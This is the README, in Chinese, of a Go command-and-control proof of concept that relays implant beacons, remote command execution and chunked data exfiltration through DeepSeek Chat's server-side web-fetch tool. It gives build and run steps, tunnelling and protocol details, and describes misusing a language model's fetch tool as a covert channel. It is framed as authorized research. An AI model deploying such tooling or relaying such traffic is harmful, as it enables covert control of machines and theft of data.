# deepseek-fetch-c2（Go 版）

[![License: MITNC-1.1](https://img.shields.io/badge/License-MITNC--1.1-red.svg)](LICENSE)

本项目是一个用于安全研究的 Go 语言 C2 PoC，验证在仅放行大模型 API 出站白名单的网络环境中，借助 DeepSeek Chat 服务端网页抓取工具（`deepseek_read_url`）作为跳板实现无直连双向通信的可行性。项目基于 Go 标准库实现了 `teamserver`、`implant` 与 `tsctl` 三端分离组件，打通了自动上线、离线任务队列、跨平台命令执行、zlib 压缩并发分片回传、重试去重与落盘持久化，并附带抓取器边界实测及 Chat 工具与独立 Fetch API 对比文档（仅限授权测试与防御研究）。

## 架构简介（拓扑与信任边界）

```
┌──────────────┐   HTTPS POST /anthropic/v1/messages   ┌──────────────────────┐
│   implant    │ ─────────────────────────────────────> │  DeepSeek 推理服务    │
│ (客户机侧)    │ <────── SSE(模型文字 + tool 元数据) ──── │  模型 + 服务端工具     │
└──────────────┘                                        └──────────┬───────────┘
                                                                    │ 服务端抓取器出网
                                                                    │ GET (只有 GET)
                                                                    ▼
┌──────────────┐   HTTP /op/* (直接连)              ┌──────────────────────────┐
│    tsctl     │ ─────────────────────────────────> │  teamserver (公网可达)    │
│  (操作端)     │ <───────────────── JSON ────────── │  sessions/tasks/results  │
└──────────────┘                                    └──────────────────────────┘
```

三类主体职责与边界：

| 主体 | 位置 | 能做什么 | 不能做什么 |
|---|---|---|---|
| `implant` | 目标客户机 | 主动出站访问 `api.deepseek.com`；本地执行命令、压缩/分片/编码与状态持久化 | 不直接连接 teamserver（由 DeepSeek 抓取器代访）；不接收任何入站连接 |
| DeepSeek 服务端 | DeepSeek 云 | 运行模型；代替客户端发起 GET 抓取；将 2xx 正文送入模型上下文，并通过 SSE 返回结果元数据与模型转述 | 不向客户端明文返回网页正文（正文加密在 `signature`）；不能回调客户机或充当持久化信箱 |
| `teamserver` | 公网可达地址（VPS/隧道/Serverless） | 接收抓取器 GET beacon；持久化 session/任务/结果；向 `tsctl` 提供 `/op/*` 管理接口；返回 **HTTP 201** 正文下发任务 | 不被 implant 直连；不能主动连接任何一方 |

> **核心特点**：teamserver 侧看到的所有 `/c2` 请求均来自 DeepSeek 服务端抓取器出口 IP，而非 implant 所在网络；抓取器仅发 GET、自动跟随 302、不向模型/客户端暴露 HTTP 状态码与响应头。完整上线/轮询/回传流程见 [docs/architecture.md](docs/architecture.md)。

## 目录结构（teamserver 与 implant 完全分开）

```
.
├── go.mod
├── Makefile
├── internal/proto/        # 双方共享的线协议(Task/HostInfo/BEGIN..END 编解码/base64url)
├── teamserver/            # 只做服务端: 持久化 session/任务/结果, /c2 + /op/* 接口
├── implant/               # 只做客户机 agent: 上线/轮询/执行/压缩分片回传
├── tsctl/                 # 操作端 CLI(连 teamserver /op/*)
├── tools/ds_ask.py        # DeepSeek 联网问答小工具
└── bin/                   # make build 产物
```

## 构建

```bash
make build        # 产出 bin/teamserver bin/implant bin/tsctl
make vet
```

## 运行

```bash
# 1) teamserver 监听(本地 8899；公网部署时放到带公网 IP 的机器上)
./bin/teamserver --port 8899 --state ./state

# 2) 客户机直接上线(自动生成并持久化 cid，无需预建 session)
export DEEPSEEK_API_KEY=sk-...
./bin/implant --server https://<公网地址/隧道>

# 3) 操作端管理(离线也能投递，任务持久化排队)
./bin/tsctl --list
./bin/tsctl --session <cid> --exec "id"
./bin/tsctl --session <cid> --exec "id" --nowait
./bin/tsctl --session <cid> --tasks
./bin/tsctl --session <cid> --results [--task <id>]
```

公网暴露：可直接部署在具备公网 IP 的主机；本地联调可用 `cloudflared tunnel --url http://127.0.0.1:8899 --protocol http2`。

### 运行演示

![运行演示：teamserver 启动、cloudflared 隧道、implant 上线轮询与 tsctl 命令执行](assets/screenshot_1.png)

> 左上：`make build` 与 `teamserver` 本地监听；右上：`cloudflared` 隧道暴露；左下：`implant` 经 DeepSeek 服务端抓取器上线、轮询并执行任务回传；右下：`tsctl --list` 查看在线会话，并通过 `--exec whoami` 下发命令与取回回显。

## 参数

**teamserver**
| 参数 | 默认 | 说明 |
|---|---|---|
| `--port` | 8899 | 监听端口 |
| `--state` | `./state` | 持久化目录(sessions/tasks/uploads/results/beacons) |
| `--timeout` | 300 | delivered 多久无结果后重投(秒) |
| `--online-window` | 30 | 无心跳多少秒视为离线(秒) |

**implant**
| 参数 | 默认 | 说明 |
|---|---|---|
| `--server` | 必填 | teamserver 公网地址(不带 /c2) |
| `--cid` | 自动 | 不填自动生成 8 字符 cid 并持久化；指定则强制使用 |
| `--key` | env `DEEPSEEK_API_KEY` | DeepSeek API Key |
| `--model` | deepseek-flash | 模型名 |
| `--interval` | 2.0 | 空闲轮询间隔(秒)；有分片/任务时不 sleep |
| `--max-cycles` | 0 | 0=无限 |
| `--timeout` | 120 | 单条命令执行超时(秒) |
| `--state` | `.implant_state.json` | 本地状态(cid/seq/分片队列/历史结果) |
| `--register-every` | 12 | 每 N 个 beacon 重发一次主机信息 |
| `--parallel` | 3 | 并发上传分片数(1=串行) |

**tsctl**：`--base`(默认 http://127.0.0.1:8899)、`--list`、`--session`、`--exec`、`--nowait`、`--wait 120`、`--tasks`、`--results`、`--task`。

## 协议要点（Go 版实现）

- beacon 全走 GET：`GET /c2?i=<cid>&s=<seq>[&h=<b64url(HostInfo)>][&rid&c&n&d&t[&z=1]]`
- 抓取器只把 **2xx** 正文送入模型：teamserver 统一回 **HTTP 201**（非 200），正文：
  - 有任务：`BEGIN:<base64({"id","cmd","s":seq})>:END`
  - 无任务：`BEGIN:<base64({})>:END`
- 客户端拿不到网页原文：SSE 中 `web_fetch_tool_result` 的 `data` 恒为空、正文加密在 `signature`；数据需模型原样转述
- 上行分片 = 结果 `zlib` 压缩(可压时) → base64url → 450 字符一片，带 `rid/c/n/d/t[&z=1]`；`--parallel` 并发上传
- 仅分片确认到达后才从本地 pending 移除；失败下轮重发。任务重投由 `History[task_id]` 去重，不重复执行
- 请求显式 `thinking:{"type":"disabled"}`（默认开启 thinking 会多花 1–5s 和 token）
- URL 长度敏感：实测 URL ≤ ~560 字符可靠，>~1000 字符模型会把 URL 截断；不要单消息多 URL（模型会改写/截断）

## 状态与持久化

- teamserver：`state/sessions.json`、`tasks.json`、`uploads.json`、`results.jsonl`、`beacons.jsonl`（原子写临时文件+rename）；重启全部保留
- implant：`--state` 指定 JSON 文件（cid/seq/待上传分片/已执行结果历史）；重启沿用 cid 并续接 seq

## 文档

详细文档在 [docs/README.md](docs/README.md)：

- [docs/architecture.md](docs/architecture.md) 架构、信任边界、完整流程、为什么需要 teamserver、持久化
- [docs/protocol.md](docs/protocol.md) 线协议与状态机
- [docs/faq.md](docs/faq.md) 关键疑问 FAQ
- [docs/feasibility.md](docs/feasibility.md) 可行性实测数据
- [docs/fetch-vs-chat.md](docs/fetch-vs-chat.md) 独立 Fetch API 与 Chat 服务端工具对比（收费/限速/适用场景/404 上传与 200 下发计费方式）
- [docs/performance.md](docs/performance.md) 延迟分析与优化记录

## 使用边界与注意

- API Key 通过环境变量读取，不写入代码。
- 所有流量经第三方模型服务，可能被内容审核或记录；仅用于授权测试与协议研究。
- 更换身份：删除本地 state 文件后启动；清空服务端数据：删除 `state/` 目录。

## 许可证

本项目采用 [MIT + No Capture License (MITNC-1.1)](LICENSE)（`LicenseRef-MITNC-1.1`，Source-Available License）。
